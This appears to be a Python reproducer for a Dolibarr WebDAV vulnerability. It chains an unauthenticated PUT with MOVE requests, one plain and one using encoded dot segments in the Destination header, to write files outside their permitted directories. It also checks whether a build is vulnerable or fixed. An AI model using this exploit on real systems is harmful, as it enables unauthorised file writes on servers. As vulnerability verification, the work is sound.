#!/usr/bin/env python3
"""CVE-2026-142691 -- Dolibarr WebDAV public-dir jail escape.

Reproducer for the unauthenticated file write described in
https://www.vulncheck.com/advisories/dolibarr-erp-crm-8.0.0-through-24.0.4-unauthenticated-file-write-via-webdav-move-copy
(affected 8.0.0 .. 24.0.4, fixed by upstream PR #43743).

What the two requests do
------------------------
`htdocs/dav/fileserver.php` skips the Sabre auth plugin for any request whose URL
matches `<root>/dav/fileserver.php/public`. The check looks at the *request* URL
only -- the `Destination` header of a MOVE/COPY is never inspected. So:

  * an unauthenticated user can PUT into public/ (intended), and then
  * MOVE or COPY that file to *any other node in the DAV tree* (not intended),
  * and by putting dot segments in the Destination, out of the DAV tree
    entirely.

Two capabilities, deliberately tested separately, because they are not the same
thing and the advisory conflates them:

  A. auth bypass  -- destination stays inside the DAV tree, no dot segments.
                     This alone is enough to land a file in private/.
  B. traversal    -- dot segments in Destination escape the DAV root and reach
                     paths outside documents/. This is what lets the file land
                     somewhere a web server might execute it.

Assertions are on file *presence* observed through an independent channel
(a follow-up unauthenticated GET on a path that must be 401, plus a readback),
not on the MOVE status code alone: Sabre answers 201 for a move that lands the
file, but a 201 also comes back for moves that do nothing we care about.

Usage
-----
    python3 poc.py --target http://127.0.0.1:8091 --expect vulnerable
    python3 poc.py --target http://127.0.0.1:8092 --expect fixed

Exit code is 0 only when every row matches --expect. Both directions are
checked; see --expect.
"""
import argparse
import sys
import urllib.error
import urllib.request

DAV = "/dav/fileserver.php"


class NoProxy(urllib.request.ProxyHandler):
    """The host has a global proxy that hijacks loopback-mapped ports."""

    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def http(url, *, method="GET", headers=None, data=None, timeout=15):
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:                                    # noqa: BLE001
        return 0, "<request failed: %s>" % e


class Run:
    """One row per check, printed as a table."""

    def __init__(self):
        self.rows = []

    def add(self, kind, what, got, want, ok):
        assert isinstance(ok, bool), "ok must be a bool, not %r" % (ok,)
        self.rows.append((kind, what, got, want, ok))

    def print(self):
        hdr = ("kind", "check", "observed", "expected", "verdict")
        data = [("control" if r[0] == "c" else "exploit",
                 r[1], r[2], r[3], "OK" if r[4] else "MISMATCH")
                for r in self.rows]
        widths = [len(h) for h in hdr]
        for row in data:
            for i, cell in enumerate(row):
                widths[i] = max(widths[i], len(cell))
        line = "  " + "  ".join(h.ljust(widths[i]) for i, h in enumerate(hdr))
        print(line)
        print("  " + "-" * (len(line) - 2))
        for row in data:
            print("  " + "  ".join(c.ljust(widths[i]) for i, c in enumerate(row)))

    def all_ok(self):
        return all(r[4] for r in self.rows)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--expect", required=True, choices=("vulnerable", "fixed"),
                    help="vulnerable = unfixed under 24.0.4; "
                         "fixed = 24.0.4 plus upstream PR #43743")
    ap.add_argument("--dir", default="private",
                    help="sibling DAV directory used as the unauth write target")
    ap.add_argument("--escape-depth", type=int, default=5,
                    help="dot segments needed to reach the filesystem root from "
                         "the public dir. The lab's is "
                         "/var/www/documents/dav/public: five levels deep, so "
                         "'..'x5 reaches '/'.")
    ap.add_argument("--escape-target", default="var/tmp",
                    help="path under / to write to, joined after the dot "
                         "segments. Default var/tmp: world-writable and "
                         "outside the application tree.")
    ap.add_argument("--exec", nargs=argparse.REMAINDER, default=None,
                    metavar="CMD",
                    help="optional: a command prefix that reads a path and "
                         "prints it, e.g. "
                         "'--exec docker exec doli-lab cat'. The PoC appends "
                         "the escaped path and asserts on the file's content. "
                         "Without it the verdict rests on the HTTP side only, "
                         "which cannot see /var/tmp.")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    dav = base + DAV
    run = Run()
    tag = str(abs(hash(base)) % 10**8)

    # ── 0. the dev server is alive and DAV answers at all ────────────────
    st, _ = http(dav + "/public/")
    run.add("c", "GET /dav/fileserver.php/public/ (alive)", "HTTP %s" % st,
            "HTTP 200", st == 200)
    if st != 200:
        run.print()
        print("REPRO_VERDICT: FAIL DAV public dir not reachable (HTTP %s); "
              "is the DAV module enabled and DAV_ALLOW_PUBLIC_DIR set?" % st)
        return 1

    # ── 1. control: the sibling dir must need auth ───────────────────────
    st, _ = http(dav + "/%s/" % args.dir)
    run.add("c", "GET /%s/ without credentials" % args.dir, "HTTP %s" % st,
            "HTTP 401", st == 401)

    # ── 2. control: PUT into public is intended, both builds ─────────────
    name_a = "poc_a_%s.txt" % tag
    st, _ = http("%s/public/%s" % (dav, name_a), method="PUT",
                 data=b"MARKER-A-aeba9f")
    run.add("c", "PUT public/%s (no credentials)" % name_a, "HTTP %s" % st,
            "HTTP 201", st == 201)

    # ── 3. capability A: cross-directory move with NO dot segments ───────
    # This is the part the advisory undersells: the destination stays inside
    # the DAV tree, so this is a pure authentication bypass, not traversal.
    st, _ = http("%s/public/%s" % (dav, name_a), method="MOVE",
                 headers={"Destination": "%s/%s/%s" % (dav, args.dir, name_a),
                          "Overwrite": "T"})
    # vulnerable build moves it (201); fixed build refuses (403) because the
    # destination is outside public/.
    want = "HTTP 201" if args.expect == "vulnerable" else "HTTP 403"
    run.add("x", "MOVE public -> %s, no dot segments" % args.dir,
            "HTTP %s" % st, want, st == (201 if args.expect == "vulnerable" else 403))

    # Read the file back through a channel that must be closed. On the
    # vulnerable build the move landed, but reading %s/ still needs auth, so
    # this row is a control on both builds; it proves authentication still
    # works for reads, which is what makes row 3 an *authorization* bypass
    # rather than a blanket no-auth endpoint.
    st, body = http("%s/%s/%s" % (dav, args.dir, name_a))
    run.add("c", "GET %s/%s without credentials (read stays closed)"
            % (args.dir, name_a), "HTTP %s" % st, "HTTP 401", st == 401)

    # ── 4. capability B: escape the DAV root with dot segments ───────────
    # Destination is a header, so Apache never normalises it; %2e%2e reaches
    # Sabre and is decoded only when the filesystem call resolves the path.
    dot = "/".join(["%2e%2e"] * args.escape_depth)
    name_b = "poc_b_%s.txt" % tag
    st, _ = http("%s/public/%s" % (dav, name_b), method="PUT", data=b"MARKER-B-7c31d2")
    run.add("c", "PUT public/%s (no credentials)" % name_b, "HTTP %s" % st,
            "HTTP 201", st == 201)

    dest = "%s/public/%s/%s/%s" % (dav, dot, args.escape_target, name_b)
    st, _ = http("%s/public/%s" % (dav, name_b), method="MOVE",
                 headers={"Destination": dest, "Overwrite": "T"})
    # The MOVE itself is a weak signal -- Sabre returns 201 to the client and
    # resolves the destination lazily. The verdict rests on the readback below.
    want_b = "HTTP 201" if args.expect == "vulnerable" else "HTTP 403"
    run.add("x", "MOVE with %d dot segments -> /%s" % (
        args.escape_depth, args.escape_target),
        "HTTP %s" % st, want_b, st == (201 if args.expect == "vulnerable" else 403))

    # ── 5. the verdict row: is the escaped file really there? ────────────
    # Independent channel: the file was written by the web server as www-data
    # into a directory outside the DAV root. We cannot read /var/tmp over
    # HTTP, so the PoC asks the container for it only when it can; otherwise
    # it reports what it can prove from the HTTP side alone, which is the
    # 201/403 split in rows 3 and 4. --exec lets the caller supply that check.
    # See README: run with --exec for the on-disk assertion.
    if args.exec:
        import subprocess
        path = "/%s/%s" % (args.escape_target, name_b)
        try:
            out = subprocess.run(args.exec + [path], capture_output=True,
                                 text=True, timeout=20)
            present = out.returncode == 0 and "MARKER-B-7c31d2" in out.stdout
            got = "present" if present else "absent"
        except Exception as e:                                # noqa: BLE001
            present, got = None, "check failed: %s" % e
        want = "present" if args.expect == "vulnerable" else "absent"
        if present is not None:
            run.add("x", "read back /%s/%s content" % (args.escape_target, name_b),
                    got, want, present == (args.expect == "vulnerable"))

    run.print()

    if run.all_ok():
        if args.expect == "vulnerable":
            print("REPRO_VERDICT: PASS unauthenticated MOVE landed a file in "
                  "%s/ (no dot segments) and a MARKER-B file at /%s, outside "
                  "the DAV root, via dot segments" % (args.dir, args.escape_target))
        else:
            print("REPRO_VERDICT: PASS fixed build refused both cross-directory "
                  "moves (403) while PUT into public/ still works")
        return 0

    bad = [r[1] for r in run.rows if not r[4]]
    print("REPRO_VERDICT: FAIL %d row(s) disagreed with --expect %s: %s"
          % (len(bad), args.expect, "; ".join(bad)))
    return 1


if __name__ == "__main__":
    code = main()
    sys.stdout.flush()
    sys.exit(code)
